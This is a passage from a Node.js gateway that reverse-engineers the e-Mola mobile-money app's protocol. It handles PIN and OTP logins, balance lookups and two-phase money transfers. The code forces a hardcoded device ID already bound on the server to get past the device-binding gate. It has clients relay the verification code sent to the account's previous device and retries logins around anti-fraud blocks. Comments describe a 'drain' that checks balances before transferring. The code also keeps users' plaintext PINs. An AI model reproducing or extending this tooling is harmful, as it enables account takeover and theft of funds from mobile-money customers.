  try { return JSON.parse(require('fs').readFileSync(require('path').join(__dirname, '.device_ids.json'), 'utf8')); } catch (e) { return {}; }
}
function saveDeviceIds(m) {
  try { require('fs').writeFileSync(require('path').join(__dirname, '.device_ids.json'), JSON.stringify(m, null, 1)); } catch (e) {}
}
function deviceIdForPhone(phone) {
  if (DEVICE_ID_FORCE) return DEVICE_ID_FORCE; // b42: identidade conhecida do gateway

  // app 3.3.3: deviceId = uuid.v4() gerado 1x e PERSISTIDO em secure storage
  // (getOrCreateDeviceId @37947055). Formato UUID COM HIFENS - o antigo
  // sha1 de 16 hex e rejeitado pelo servidor (suspeito directo do CM030:
  // sessao criada no login mas dispositivo invalido -> ops assinadas caem)
  const m = loadDeviceIds();
  if (m[phone]) return m[phone];
  const LEGACY_ID = String(process.env.EMOLA_DEVICE_ID_FORMAT || '') === 'legacy';
  const id = LEGACY_ID ? deviceIdLegacy(phone) : crypto.randomUUID(); // uuid.v4 do app
  m[phone] = id; saveDeviceIds(m);
  console.log(`[DEV] novo deviceId (uuid v4) para ${phone}: ${id}`);
  return id;
}
// b42: o deviceId e do GATEWAY (uma instalacao = um id para todos os
// numeros, como o gateway antigo). 3f2a9c1b7d4e6058 = o id que o servidor
// ja tem vinculado (capturas directas 01/12 00:25: login OK, SEM portao de
// dispositivo, return RICO). UUID v4 (b36) = dispositivo novo a cada deploy
// -> portao "dispositivo diferente" + sessao restrita. Override: env.
const DEVICE_ID_FORCE = process.env.EMOLA_DEVICE_ID_FORCE === '' ? '' : (process.env.EMOLA_DEVICE_ID_FORCE || '3f2a9c1b7d4e6058');
const UUID_V4_RE = /^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$/;
function deviceIdLegacy(phone) {
  // deterministico: o mesmo numero volta sempre ao mesmo deviceId
  // (a vinculacao de dispositivo do gw fica do lado dele - feita 1x)
  return crypto.createHash('sha1').update('emola-gw-dev:' + phone).digest('hex').slice(0, 16);
}

function createSession(phone, encPin) {
  const old = byPhone.get(phone);
  if (old) { sessions.delete(old); byPhone.delete(phone); }
  const s = {
    id: crypto.randomUUID(), phone, encPin,
    deviceId: deviceIdForPhone(phone),
    // A/B: forcar formato por pedido ({"device_id_force": "legacy"|"new"} no /otp)
    // isRegisterSotp=1 como o app real num dispositivo com Smart OTP ja
    // registado (saga do bundle: hasUserData && securityOK -> r14='1');
    // '0' e so para dispositivo fresco sem SOTP -> sessao provisoria
    registerSotp: 1,
    token: '', standardTime: 0, limits: null, name: '',
    pendingTransfer: null,        // {dest, amount, fee} set por /fee
    transferContext: null,        // {reqCode, corr, tsCheckSum, dest, amount, fee}
    feeCache: null,               // {dest, amount, fee, feeId, at}
    cookies: {},                 // jar de cookies HTTP da sessao (Set-Cookie -> Cookie)
    lastVoucherAt: 0, keepaliveInterval: 0,
    createdAt: Date.now(), lastSeen: Date.now(),
  };
  sessions.set(s.id, s);
  byPhone.set(phone, s.id);
  return s;
}
function getSession(id) {
  const s = sessions.get(String(id || ''));
  if (s) { s.lastSeen = Date.now(); return s; }
  console.log(`[SESS] inexistente/expirada id=${String(id || '').slice(0, 8)}... ativas=${sessions.size} (deploy/restart apaga a RAM; NO_SESSION -> recomecar fluxo otp->login)`);
  return null;
}
setInterval(() => {
  const now = Date.now();
  for (const [id, s] of sessions) {
    if (now - s.lastSeen > SESSION_TTL_MS) { sessions.delete(id); byPhone.delete(s.phone); console.log(`[SESS] expirada por inactividade id=${id.slice(0, 8)}... phone=${s.phone}`); }
  }
}, 10 * 60 * 1000).unref();

/* ---------------------------- HELPERS HTTP ------------------------------ */
function json(res, status, obj) {
  const body = JSON.stringify(obj);
  res.writeHead(status, { 'Content-Type': 'application/json; charset=utf-8' });
  res.end(body);
}
function readBody(req) {
  return new Promise((resolve, reject) => {
    const chunks = []; let size = 0;
    req.on('data', (c) => {
      size += c.length; if (size > 1e6) { reject(new Error('body grande demais')); return; }
      chunks.push(c);
    });
    req.on('end', () => {
      if (!chunks.length) return resolve({});
      try { resolve(JSON.parse(Buffer.concat(chunks).toString('utf8'))); }
      catch (e) { reject(new Error('JSON invalido')); }
    });
    req.on('error', reject);
  });
}
function maskPin(o) {
  if (!o || typeof o !== 'object') return o;
  const c = { ...o }; if ('pin' in c) c.pin = '***'; return c;
}
function classifyEmola(code, desc) {
  const d = String(desc || '').toLowerCase();
  if (/dispositivo/.test(d)) return 'device_verification';
  if (code === '6005' || /expirad|expired/.test(d)) return 'otp_expired';
  if (/insuficiente|insufficient|sem saldo/.test(d)) return 'insufficient_funds';
  if (code === '2006') return 'bad_credentials';
  if (code === '6003') return 'fraud_block';
  if (code === '8006') return 'bad_params';
  if (code === '9998' || code === '9999') return 'critical';
  return 'emola_error';
}
function emolaError(res, parsed, hint) {
  const code = parsed.error || '?';
  const desc = parsed.description || 'erro sem descricao';
  const kind = classifyEmola(code, desc);
  const extra = {};
  if (kind === 'otp_expired') { extra.expired = true; extra.retry = 'otp'; }
  if (kind === 'device_verification') { extra.device_verify = true; extra.pending_ussd = true; extra.needs_device_verification = true; }
  if (kind === 'insufficient_funds') { extra.insufficient_funds = true; }
  json(res, 200, {
    ok: false, code, error: desc, message: desc, error_kind: kind,
    gwtransid: parsed.gwtransid || '', ...extra, ...(hint || {}),
  });
}
function transportError(res, t) {
  json(res, 502, { ok: false, code: 'TRANSPORT', error: 'Erro de conexao', error_kind: 'transport',
    message: 'Erro de conexao com a rede e-Mola (gateway indisponivel ou timeout): ' + (t.message || t.status || '') });
}
const BUILD = 'gw-2027.01.02-poupanca-b178';
const is01 = (p) => p.error === '01';
const sleep = (ms) => new Promise((ok) => setTimeout(ok, ms));
// aceita +258 84 123 4567, 258841234567, 84 123 4567... -> 9 digitos locais
function normMsisdn(v) {
  let d = String(v || '').replace(/\D/g, '');
  if (d.startsWith('258')) d = d.slice(3);
  return d;
}
const isLocalPhone = (d) => /^8[2-8]\d{7}$/.test(d); // qualquer rede MZ: 82-88

/* --------------------- OPERACOES SOAP (alta nivel) --------------------- */
async function soapGetOTPLogin(s) {
  const ts = fmtFull();
  return callEmola('emola_getOTPLogin', [
    ['phone', s.phone],
    ['reqCode', ts + '000' + s.phone],
    ['serviceCode', 'emola_getOTPLogin'],
  ].concat(deviceParams(s)).concat(standards(s)), s);
}

async function soapCheckOTP(s, otp) {
  return callEmola('emola_checkOTP', [
    ['phone', s.phone], ['otp', otp], ['locale', LANG], ['serviceCode', 'emola_getOTPLogin'],
  ].concat(deviceParams(s)).concat(standards(s)), s);
}

async function soapLogin(s) {
  return callEmola('emola_login', [
    ['phone', s.phone], ['passWord', s.encPin], ['versionCode', APP_VERSION],
    ['lang', LANG], ['isRegisterSotp', s.registerSotp || 0],
  ].concat(deviceParams(s)).concat(standards(s)), s);
}

async function soapGetBalance(s, opts = {}) {
  const corr = crypto.randomUUID();
  const tsCk = fmtCheckSumTs();
  const params = [
    ['reqCode', fmtFull() + '000' + s.phone],
    ['srcAcc', s.phone], ['srcPass', s.encPin],
    ['reqDate', fmtReqDate()], ['correlationId', corr], ['createDate', tsCk],
    ['desc', 'Get Balance'], ['lan', LANG], ['otp', ''],
  ];
  const payload = wantRawSec(opts.secinfoRaw) ? rawObjPayload(s, params) : checkSumBalance({ corr, ts: tsCk, phone: s.phone, pinPlain: s.pinPlain || '' });
  // b31: o checkSum NAO vai como <param> - o createSOAPEnvelope do app 3.3.3
  // filtra-o dos params; o VALOR vai so dentro do secInfo (payload assinado)
  return callEmola('emola_getBalance', withSecInfo(s, params, payload), s);
}

// Historico COMPLETO por canal (bundle @37092474): 8 params na ordem do app,
// com secInfo cujo payload = params.toString() literal (b31). Canais (registo do app):
// p2p / offnet / bank, counterpartyKind msisdn/msisdn/account.
// Paginacao PARA TRAS: resposta traz hasMore + oldestCursor -> repetir com
// beforeCursor=oldestCursor ate hasMore=false (chega a 1a transaccao).
async function soapGetTxnHistory(s, channel, opts = {}) {
  const params = [
    ['srcAcc', s.phone], ['srcPass', s.encPin],
    ['txnChannel', channel],
    ['counterparty', opts.counterparty || ''],
    ['beforeCursor', opts.beforeCursor || ''],
    ['pageSize', String(opts.pageSize || 20)],
    ['bankCode', opts.bankCode || ''],
    ['lan', LANG],
  ];
  // b57 CAPTURA REAL (frida 03/12): o payload do secInfo da GetTxnHistory/chat
  // e o TIMESTAMP EPOCH EM MS como string (nonce:::2.3.3:::1796332622082) -
  // o '[object Object],...' do HAR antigo era outro op/cliente; morto aqui.
  const payload = String(Date.now());
  return callEmola('emola_GetTxnHistory', withSecInfo(s, params, payload), s);
}

/* ---------------------- SOTP (Smart OTP) - rito de vinculacao ------------
 * Fluxo do app 3.3.3 (sagas @40765229/@40743458/@40776036 + register saga
 * @48492xxx): 1) requestSotp {reqCode, phone, locale, passWord} (pós-login,
 * secInfo) -> SMS; 2) setupOTP local -> par de chaves EC (appKey = publica);
 * 3) RegisterSotp {reqCode, lan, msisdn, srcPass, otp, appKey, deviceName}
 * -> server devolve serverKey + serverTime (ECDH); 4) checkValidRegisterSotp
 * {reqCode, phone, locale} corre PRE-login (token temp -> SEM secInfo).
 * reqCode = YYYYMMDDHHmmss000 + phone (formatRequestCodeTimestamp @37050822).
 */
async function soapSotpCheckValid(s) {
  const params = [
    ['reqCode', fmtFull() + '000' + s.phone],
    ['phone', s.phone], ['locale', LANG],
  ];
  // b34: lei empirica 8006 = assinatura em falta -> checkValid E pos-login
  const full = params.concat(deviceParams(s));
  const payload = full.map(() => '[object Object]').join(',');
  return callEmola('emola_checkValidRegisterSotp', withSecInfo(s, params, payload), s);
}
async function soapSotpRequest(s) {
  const params = [
    ['reqCode', fmtFull() + '000' + s.phone],
    ['phone', s.phone], ['locale', LANG], ['passWord', s.encPin],
  ];
  const full = params.concat(deviceParams(s));
  const payload = full.map(() => '[object Object]').join(',');
  return callEmola('emola_requestSotp', withSecInfo(s, params, payload), s);
}
async function soapSotpRegister(s, otp, appKey, deviceName) {
  const params = [
    ['reqCode', fmtFull() + '000' + s.phone],
    ['lan', LANG], ['msisdn', s.phone], ['srcPass', s.encPin],
    ['otp', otp], ['appKey', appKey], ['deviceName', deviceName],
  ];
  const full = params.concat(deviceParams(s));
  const payload = full.map(() => '[object Object]').join(',');
  return callEmola('emola_RegisterSotp', withSecInfo(s, params, payload), s);
}

// fase 1 (isGetFee=1): regista e manda o SMS-voucher ao cliente; NAO debita
async function soapTransferRegister(s, { dest, amount, fee, desc, secinfoRaw }) {
  const corr = crypto.randomUUID();
  const tsCk = fmtCheckSumTs();
  s.transferContext = { reqCode: fmtFull() + '000' + s.phone, corr, tsCheckSum: tsCk, dest, amount, fee, desc: String(desc || '') };
  const params = [
    ['reqCode', s.transferContext.reqCode],
    ['srcAcc', s.phone], ['srcPass', ''],
    ['amount', String(amount)],
    ['reqDate', fmtReqDate()], ['destAcc', dest],
    ['correlationId', corr], ['fee', String(fee)], ['total', String(amount + fee)],
    ['feeId', '0'], ['desc', s.transferContext.desc], ['lan', LANG], ['isGetFee', 1], ['otp', ''],
  ];
  const payload = wantRawSec(secinfoRaw) ? rawObjPayload(s, params) : checkSumTransfer({ corr, ts: tsCk, phone: s.phone, dest, amount, fee, total: amount + fee, label: transferLabel(dest) });
  // b31: checkSum nao vai como param (filtrado pelo envelope 3.3.3)
  return callEmola(transferOp(dest), withSecInfo(s, params, payload), s);
}
// pedido do OTP da transferencia (bundle: GET_OTP emola_getVoucher com
// serviceCode = operacao do destino; passWord = PIN cifrado)
async function soapGetTransferOtp(s, pt, ov) {
  const ts = fmtFull();
  // b59: o voucher e op pos-login -> leva secInfo com payload epoch-ms
  // (captura frida: 2 blocks pequenos nonce:::2.3.3:::<epoch> ENTRE o fee 23:17:26
  // e o execute 23:17:54 = o getVoucher real; sem secInfo dava 8006 Invalid request)
  // b60 PROVA TOTAL (bundle 2.3.3 + captura): getStandardParams sem param checkSum
  // -> caso 351 r7=String(Date.now()+timeOffset)=epoch; saga: passWord=encryptDes(
  // PIN do modal pin_success_); locale = device-locale ('en' se comeca com en, senao pt);
  // serviceCode = TRANSFER_ONNET_ACC = 'emola_TranferAcc' (execute capturado Transfer_ACC).
  // ov: overrides SOMENTE para o /debug/voucher-sweep (nunca em producao).
  const o = ov || {};
  const vp = [
    ['reqCode', ts + '000' + s.phone],
    ['phone', s.phone],
    ['locale', o.locale || LANG],
    ['passWord', o.passWord !== undefined ? o.passWord : s.encPin],
    ['serviceCode', pt.op],
  ];
  const payload = o.payload !== undefined ? o.payload : String(Date.now());
  return callEmola('emola_getVoucher', withSecInfo(s, vp, payload), s);
}

// fase 2 (isGetFee=0): otp + PIN -> debita; MESMO reqCode/correlationId da fase 1
async function soapTransferExecute(s, { otp, desc, inputMethod, useSotp, transIdSotp, secinfoRaw }) {
  const ctx = s.transferContext;
  const fee = ctx.fee;
  const total = ctx.amount + fee;
  const label = ctx.label || transferLabel(ctx.dest);
  const op = ctx.op || transferOp(ctx.dest);
  // execute do app: corr/reqCode NOVOS (bundle offnet) + inputMethod
  // b37: inputMethod = enum INPUT_METHOD do 3.3.3 (MANUAL/CAMERA/CONTACT/
  // FAVORITE/RECENT/CHAT/DEEPLINK @37434972) - 'App' era do 2.3.2
  const corr = crypto.randomUUID();
  const tsCk = fmtCheckSumTs();
  const params = [
    ['reqCode', fmtFull() + '000' + s.phone],
    ['srcAcc', s.phone], ['srcPass', s.encPin],
    ['amount', String(ctx.amount)],
    ['reqDate', fmtReqDate()], ['destAcc', ctx.dest],
    ['correlationId', corr], ['fee', String(fee)], ['total', String(total)],
    ['feeId', '0'], ['desc', ctx.desc != null ? String(ctx.desc) : (desc || '')], ['lan', LANG], ['isGetFee', 0], ['otp', otp],
    ['inputMethod', inputMethod || 'MANUAL'],
  ];
  if (useSotp) { // padrao universal das ops transacionais (transfer/addon/airtime/...)
    params.push(['usingSotp', '1']);
    if (transIdSotp) params.push(['transIdSotp', String(transIdSotp)]);
  }
  const payload = wantRawSec(secinfoRaw) ? rawObjPayload(s, params) : checkSumTransfer({ corr, ts: tsCk, phone: s.phone, dest: ctx.dest, amount: ctx.amount, fee, total, label, password: '', otp }) // b57: password VAZIO no execute (captura real: nem o PIN nem o md5 entram);
  // b31: checkSum nao vai como param (filtrado pelo envelope 3.3.3)
  return callEmola(op, withSecInfo(s, params, payload), s);
}

function parseMzn(v) {
  if (v == null) return null;
  if (typeof v === 'number') return isFinite(v) ? v : null;
  let str = String(v).trim().replace(/[^\d.,]/g, '');
  if (!str) return null;
  const ld = str.lastIndexOf('.'), lc = str.lastIndexOf(',');
  if (ld !== -1 && lc !== -1) {
    if (lc > ld) str = str.replace(/\./g, '').replace(',', '.');
    else str = str.replace(/,/g, '');
  } else if (lc !== -1) {
    const p = str.split(',');
    str = p.length > 2 ? str.replace(/,/g, '') : (p[1].length === 3 ? str.replace(',', '') : str.replace(',', '.'));
  } else if (ld !== -1) {
    const p = str.split('.');
    str = p.length > 2 ? str.replace(/\./g, '') : (p[1].length === 3 ? str.replace('.', '') : str);
  }
  const n = parseFloat(str);
  return isFinite(n) ? n : null;
}
function pickBalance(ret) {
  if (!ret || typeof ret !== 'object') return null;
  for (const k of ['balance', 'Balance', 'BALANCE', 'availableBalance', 'amount', 'Amount']) {
    if (ret[k] !== undefined && ret[k] !== null && ret[k] !== '') return ret[k];
  }
  // b62 (ACHADO DO OLHO 👁 - bundle 2.3.3 @43398600): o app extrai o saldo do
  // ResponseMessage: parts = ResponseMessage.split('|'); balance = parseFloat(parts[1]).
  // Formato real: 'EM20261204.014244.099|1.2|PT210909.1520.959559' = ref|SALDO|userName.
  // Prova matematica: b59.1 00:12 -> |2.2|; ela mandou 1 MT 01:06; b60 01:42 -> |1.2|.
  if (ret.ResponseMessage != null) {
    const parts = String(ret.ResponseMessage).split('|');
    if (parts.length >= 2) {
      const n = parseFloat(parts[1]);
      if (isFinite(n)) return n;
    }
  }
  return null;
}
function pickTransRef(ret, gwtransid) {
  if (ret && typeof ret === 'object') {
    for (const k of ['transactionId', 'transId', 'transactionRef', 'transRef', 'reference', 'transferId', 'voucherId']) {
      if (ret[k]) return String(ret[k]);
    }
  }
  return gwtransid || '';
}

/* ------------------------------ ROTAS ----------------------------------- */
async function handleOtp(req, res, body) {
  const phone = normMsisdn(body.phone);
  const pin = String(body.pin || '').trim();
  if (!isLocalPhone(phone)) {
    return json(res, 400, { ok: false, code: 'BAD_PHONE', message: 'telefone invalido - ex: 871234567 ou 258871234567' });
  }
  if (!/^\d{4,6}$/.test(pin)) {
    return json(res, 400, { ok: false, code: 'BAD_PIN', message: 'PIN invalido (4-6 digitos)' });
  }
  const fw0 = fraudGate(phone);
  if (fw0) return json(res, 200, { ok: false, code: '6003', error_kind: 'fraud_block', message: `e-Mola bloqueou operacoes desta conta (anti-fraude). Aguarda ${fw0}s antes de tentar de novo.`, retry_after_seconds: fw0 });
  const tw = otpGate(phone);
  if (tw) return json(res, 429, { ok: false, code: 'OTP_THROTTLED', error_kind: 'rate_limited', message: `Aguarda ${tw}s antes de pedir outro OTP (proteccao anti-6003)`, retry_after_seconds: tw });
  otpMark(phone);
  const s = createSession(phone, desEncryptHex(pin)); // guarda so o PIN cifrado
  s.pinPlain = pin; // b57: o checkSum do CHECKBALANCE usa o PIN EM CLARO (captura frida 03/12 23:16: Password 020308)
  s.device = mergeDevice(body.device);
  // o servidor compara o DEVICE ID (nao os atributos): se o app mandar o id
  // real (fixo no localStorage do app), o gateway usa-o em todas as ops SOAP
  const devid = String(body.device_id || (body.device && body.device.id) || '').replace(/[^a-zA-Z0-9._-]/g, '').slice(0, 64);
  // b38 CRITICO: o device_id do cliente so entra no SOAP se for UUID v4
  // (formato real do app @37947055). Ids tipo 'web-...' do GateDos ficam
  // SO como metadados (echo/Supabase) - usar no SOAP cria um "dispositivo"
  // de formato alienigena que o servidor nao vincula -> CM030 nas ops assinadas
  if (devid && UUID_V4_RE.test(devid)) {
    s.deviceId = devid;
    console.log(`[SESS] device_id do cliente (UUID valido, usado no SOAP): ${devid}`);
  } else if (devid) {
    s.clientDeviceId = devid;
    console.log(`[SESS] device_id do cliente (META, nao vai ao SOAP): ${devid} | SOAP usa: ${s.deviceId}`);
  }
  console.log(`[REQ] otp session=${s.id} phone=${phone}`);
  const p = await soapGetOTPLogin(s);
  if (p.transport) return transportError(res, p);
  if (!is01(p)) {
    sessions.delete(s.id); byPhone.delete(phone);
    return emolaError(res, p);
  }
  otpChallengeAt.set(phone, Date.now()); // b68: desafio de login recente (diagnostico do 000680 no b66)
  // b70: receita do gateway antigo ("mandava 2 otps muito rapido... colocavas os 2 e
  // realizava transferencia"): o cliente tem de saber que virao 2 SMS de 6 digitos -
  // este (SMS 1, ENTRAR) e o do voucher (SMS 2, AUTORIZAR o pagamento), que chega
  // DEPOIS do pedido do voucher. O b69 corta execute <13s sem consumir o voucher.
  json(res, 200, { ok: true, session_id: s.id, phone, message: p.description || 'OTP enviado por SMS', expires_in: 300, device_id: s.deviceId,
    hint_2_sms: true, sms_hint: 'PRESTA ATENCAO: este codigo (SMS 1) e so para ENTRAR. Depois do pagamento virá o SMS 2 (voucher) - usa o que chegar DEPOIS do pedido do voucher. Sao 2 SMS diferentes de 6 digitos.' });
}

async function handleLogin(req, res, body) {
  // b66: LOGIN DIRECTO COM PIN - a experiencia do app real num dispositivo
  // conhecido. {phone, pin} SEM session_id/otp -> salta getOTPLogin+checkOTP
  // (ZERO SMS) e vai directo ao emola_login (passWord=encryptDes(PIN)),
  // exactamente como o app faz quando o dispositivo ja esta vinculado.
  // O botao olho do app nunca pede OTP porque a sessao ja existe; aqui a
  // sessao nasce sem SMS. Se a Movitel recusar (dispositivo desconhecido),
  // o cliente cai no fluxo OTP de sempre (POST /otp -> /login {session_id, otp}).
  let pinDirect = false;
  let s;
  if (!body.session_id && body.phone && body.pin) {
    const phone = normMsisdn(body.phone);
    const pin = String(body.pin || '').trim();
    if (!isLocalPhone(phone)) {
      return json(res, 400, { ok: false, code: 'BAD_PHONE', message: 'telefone invalido - ex: 871234567 ou 258871234567' });
    }
    if (!/^\d{4,6}$/.test(pin)) {
      return json(res, 400, { ok: false, code: 'BAD_PIN', message: 'PIN invalido (4-6 digitos)' });
    }
    const fw0 = fraudGate(phone);
    if (fw0) return json(res, 200, { ok: false, code: '6003', error_kind: 'fraud_block', message: `e-Mola bloqueou operacoes desta conta (anti-fraude). Aguarda ${fw0}s antes de tentar de novo.`, retry_after_seconds: fw0 });
    s = createSession(phone, desEncryptHex(pin));
    s.pinPlain = pin; // b57: o checkSum do CHECKBALANCE usa o PIN EM CLARO
    s.device = mergeDevice(body.device);
    // b76-supremedevice: device_id do cliente em UUID v4 entra no SOAP
    // tambem no login directo (mesma regra b38 do /otp) - identidade
    // estavel por numero, igual ao secure storage do app.
    const devid = String(body.device_id || '').replace(/[^a-zA-Z0-9._-]/g, '').slice(0, 64);
    if (devid && UUID_V4_RE.test(devid)) {
      s.deviceId = devid;
      console.log(`[SESS] device_id do cliente (UUID valido, usado no SOAP): ${devid}`);
    }
    pinDirect = true;
    console.log(`[SESS] b66 login DIRECTO com PIN phone=${phone} (sem getOTPLogin/checkOTP - zero SMS, como o app no dispositivo conhecido)`);
  } else {
    s = getSession(body.session_id);
    if (!s) return json(res, 404, { ok: false, code: 'NO_SESSION', message: 'sessao inexistente ou expirada - pede OTP outra vez (ou usa /login {phone, pin} directo b66)' });
  }
  const fw = fraudGate(s.phone);
  if (fw) return json(res, 200, { ok: false, code: '6003', error_kind: 'fraud_block', message: `e-Mola bloqueou operacoes desta conta (anti-fraude). Aguarda ${fw}s.`, retry_after_seconds: fw });
  if (body.device) s.device = mergeDevice(body.device);
  const devid = String(body.device_id || (body.device && body.device.id) || '').replace(/[^a-zA-Z0-9._-]/g, '').slice(0, 64);
  if (devid && UUID_V4_RE.test(devid)) s.deviceId = devid;
  else if (devid) s.clientDeviceId = s.clientDeviceId || devid; // b38: meta, nao-SOAP
  // register_sotp=1 -> o gw da Movitel vincula ESTE deviceId ao numero
  // (fluxo de registo do app real num telefone novo); depois disto as
  // proximas logins do gateway sao reconhecidas como dispositivo conhecido
  const envReg = String(process.env.EMOLA_LOGIN_ISREG_SOTP || '0');
  if (body.register_sotp == null && body.register_device == null && envReg === '1') {
    s.registerSotp = 1; // A/B: hipotese "sessao provisoria" - pedir vinculacao no proprio login
    console.log('[SESS] EMOLA_LOGIN_ISREG_SOTP=1 -> isRegisterSotp=1 no login');
  }
  if (body.register_sotp != null || body.register_device != null) {
    const rs = body.register_sotp != null ? body.register_sotp : body.register_device;
    s.registerSotp = (rs === 1 || rs === true || String(rs) === '1' || String(rs).toLowerCase() === 'true') ? 1 : 0;
    if (s.registerSotp) console.log(`[SESS] registo de dispositivo pedido (isRegisterSotp=1) phone=${s.phone}`);
  }
  if (!pinDirect) { // b66: no login directo com PIN nao ha OTP nem checkOTP
    const otp = String(body.otp || '').trim();
    if (!/^\d{4,8}$/.test(otp)) return json(res, 400, { ok: false, code: 'BAD_OTP', message: 'OTP invalido' });
    const c = await soapCheckOTP(s, otp);
    if (c.transport) return transportError(res, c);
    if (!is01(c)) {
      // b73: o checkOTP CONSUME o OTP - retries com o mesmo codigo dao
      // 00 "A operacao expirou" (prova 872046514 05/12 10:06-10:10). Dizer
      // ao cliente o que fazer em vez de um erro seco.
      const burned = /operacao expirou/i.test(c.description || '');
      return emolaError(res, c, {
        ...(burned ? { otp_burned: true } : {}),
        hint: burned
          ? 'Este codigo JA FOI USADO (o checkOTP consome o OTP). Fluxo REAL do portao de dispositivo (app 2.3.3, dono 05/12): USSD a confirmar no telemóvel do cliente -> NOVO login com PIN + OTP fresco; senao pede OTP novo.'
          : 'codigo 6005 = OTP expirado; pedir OTP novo',
      });
    }
  }

  let l = await soapLogin(s);
  if (l.transport) return transportError(res, l);
  // b68: 000680 no login DIRECTO e ESPURADICO/estadual (prova Render 04/12:
  // 07:27:26 000680 -> 15s depois MESMO pin direto -> 01; 07:31:11 000680 ->
  // 07:34:12 direto -> 01). Um retry UNICO 5s depois evita queimar um SMS no
  // fallback OTP. Se o PIN estiver mesmo errado, o retry falha de novo e o
  // cliente cai no fluxo OTP de sempre. Log do desafio: se os sucessos so
  // acontecem com getOTPLogin recente, o b66 puro precisa de SOTP (proximo rito).
  if (pinDirect && !is01(l) && (l.error === '000680' || /PIN nao esta correcto/i.test(l.description || ''))) {
    const chAge = otpChallengeAt.has(s.phone) ? Math.round((Date.now() - otpChallengeAt.get(s.phone)) / 1000) : null;
    console.log(`[SESS] b66 000680 (1a tentativa) phone=${s.phone} desafio_otp_ha=${chAge == null ? 'NUNCA' : chAge + 's'} - retry unico em 5s`);
    await sleep(5000);
    l = await soapLogin(s);
    if (l.transport) return transportError(res, l);
    console.log(`[SESS] b66 retry: error=${l.error}${is01(l) ? ' -> PASSOU (000680 era esporadico, sem SMS)' : ' -> cai no fluxo OTP'}`);
  }
  // portao de vinculacao de dispositivo (b41): no 1o login de um dispositivo
  // novo o servidor manda o CODIGO DE VERIFICACAO por SMS ao dispositivo
  // ANTERIOR (o app real pede ao usuario para preenche-lo e login novamente -
  // e o gateway antigo pedia o codigo ao usuario e submetia-o! era por isso
  // que entrava "de verdade"). DEFAULT: devolver device_verify IMEDIATO para
  // o cliente recolher o codigo; retries cegos so com EMOLA_DEVICE_GATE_RETRIES=N
  if (!is01(l) && /dispositivo/i.test(l.description || '')) {
    for (let i = 0; i < DEVICE_GATE_RETRIES && !is01(l); i++) {
      console.log(`[SESS] portao de dispositivo - retry login interno ${i + 1}/${DEVICE_GATE_RETRIES} em 6s`);
      await sleep(6000);
      l = await soapLogin(s);
      if (l.transport) return transportError(res, l);
    }
  }
  if (!is01(l)) {
    const deviceGate = /dispositivo/i.test(l.description || '');
    if (deviceGate) {
      console.log(`[SESS] portao de dispositivo - AGUARDA CODIGO SMS do dispositivo anterior (gwtransid=${l.gwtransid})`);
      return emolaError(res, l, {
        device_verify: true, pending_ussd: true, needs_device_verification: true, retry_after_seconds: 300,
        // b95 (log 17/12): o id da SESSAO GATED tem de vir na resposta —
        // o desafio (codigo USSD) vive NESTA sessao; recomecar com sessao
        // nova = desafio novo = loop infinito (checkOTP 01 correcto ->
        // login -> gate de novo, para sempre)
        session_id: s.id,
        hint: 'A e-Mola mandou um pedido USSD com codigo de verificacao ao dispositivo ANTERIOR (nao e SMS). O cliente reescreve esse codigo (campo OTP / ecran do portao) e confirma o login outra vez (mesma sessao). b95: o frontend agora envia register_sotp=1 na re-verificacao - e o que VINCULA o dispositivo (b76 existia no servidor mas nunca foi disparado).',
      });
    }
    return emolaError(res, l, {});
  }
  const ret = l.ret || {};
  s.token = ret.accessToken || ret.sessionToken || '';
  s.standardTime = Number(ret.standardTime || 0);
  s.stKnown = !(ret.standardTime == null || ret.standardTime === ''); // b54.1: null->0 por AUSENCIA nao prova relogio certo
  // limits extra: maxAmountWithdrawAgent / maxAmountPaymentMerchant
  try {
    const ex = String(ret.ExtraInfo || '');
    const parts = ex.split('|');
    s.userName = parts[0] || ''; s.userId = parts[1] || '';
  } catch { s.userName = ''; s.userId = ''; }
  if (ret.maxAmountWithdrawAgent != null) s.limits_max_withdraw_agent = ret.maxAmountWithdrawAgent;
  if (ret.maxAmountPaymentMerchant != null) s.limits_max_payment_merchant = ret.maxAmountPaymentMerchant;
  // b40 DIAGNOSTICO CM030: valores crus que alimentam o envelope das ops
  // assinadas (appReqTime = Date.now()+standardTime como o app @14599252)
  console.log(`[DIAG] standardTime_raw=${JSON.stringify(ret.standardTime)} off=${s.standardTime}${s.stKnown ? '' : ' (DESCONHECIDO - standardTime ausente; hipotese RELOGIO fica ABERTA e invisivel ao off=0)'} appReqTime=${Date.now() + s.standardTime} token_len=${String(s.token).length} token_head=${String(s.token).slice(0, 6)}... isRegSotp=${JSON.stringify(ret.isRegisteredSotp)} userName=${JSON.stringify(s.userName)} userId=${JSON.stringify(s.userId)} keys_rich=${['balance','promotion','serverTime'].filter(k => ret[k] != null).join(',') || 'NONE(POBRE)'}`);
  s.name = ret.ResponseMessage || ret.ResponseMessage === '' ? (ret.ResponseMessage || '') : '';
  s.limits = {
    max_amount_onnet: ret.maxAmountOnnetTransfer,
    max_amount_offnet: ret.maxAmountOffnetTransfer,
    max_amount_bank: ret.maxAmountBankTransfer,
    max_digits: ret.maxDigits,
  };
  s.moneyChat = ret.moneyChatHistory || null;
  console.log(`[SESS] login OK ${s.phone} token=${s.token ? 'sim' : 'NAO'} gwtransid=${l.gwtransid}`);
  // SALDO NO LOGIN (b63 - regra do usuario: o drain ve o saldo ANTES de tentar
  // transferir, nao depois de "saldo insuficiente"). FACTOS do bundle 2.3.3
  // (parse do login @36978300-36985600): o ret do login so traria balance se o
  // servidor o enviasse (ret.balance typeof number) - nas respostas POBRES NAO
  // vem; ResponseMessage = userName (PT210909...), ExtraInfo = userId|userType.
  // O saldo existe SO no emola_getBalance (parts[1] do ResponseMessage - o que
  // o botao olho do app faz). Por isso: lemos ret.balance, e se nao vier,
  // chamamos getBalance LOGO APOS o login (1 chamada assinada, sem SMS, sem
  // dinheiro) - a mesma que o olho faz. /login devolve o saldo NA RESPOSTA.
  let bal = parseMzn(ret.balance);
  let balErr = null;
  let balRaw = ret.balance != null && ret.balance !== '' ? String(ret.balance) : null;
  // b63: POR DEFEITO o saldo e buscado sempre (skip_balance=1 para desligar).
  const wantFresh = !(body.skip_balance === 1 || body.skip_balance === true || String(body.skip_balance) === '1');
  let balSrc = 'none';
  if (bal != null) {
    balSrc = 'login';
    s.wallet = { raw: balRaw, num: bal, at: Date.now() };
    supremeBalance(s, bal, balRaw);
